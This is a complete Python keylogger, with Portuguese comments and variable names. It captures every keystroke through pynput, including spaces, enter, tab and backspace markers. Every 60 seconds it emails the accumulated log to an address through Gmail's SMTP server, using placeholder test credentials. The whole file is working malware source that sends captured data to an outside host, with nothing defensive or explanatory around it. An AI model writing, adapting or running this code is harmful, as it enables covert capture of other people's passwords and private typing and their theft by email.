from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

EMAIL_ORIGEM = "seu_email_de_teste"
EMAIL_DESTINO = "seu_email_de_teste"
SENHA_EMAIL = "senha_do_google_app_do_seu_email_de_teste"

log = ""

def enviar_email():
    global log
    if log:
        msg = MIMEText(log, "plain", "utf-8")
        msg['Subject'] = "Dados capturados com o keyLogger"
        msg['From'] = EMAIL_ORIGEM
        msg['To'] = EMAIL_DESTINO

        try:
            server = smtplib.SMTP('smtp.gmail.com', 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print(f"Erro ao enviar email: {e}")

        log = ""  # Limpa o log após enviar o email

    # Agendar o envio do proximo email a cada 60 segundos
    Timer(60, enviar_email).start()

def on_press(key):
    global log
    try:
        log += key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.tab:
            log += "\t"
        elif key == keyboard.Key.backspace:
            log += "[<]"
        elif key == keyboard.Key.esc:
            log += " [ESC] "
        else:
            pass  # Ignorar control, shift, etc...

# Iniciar o keylogger e o envio automático
with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()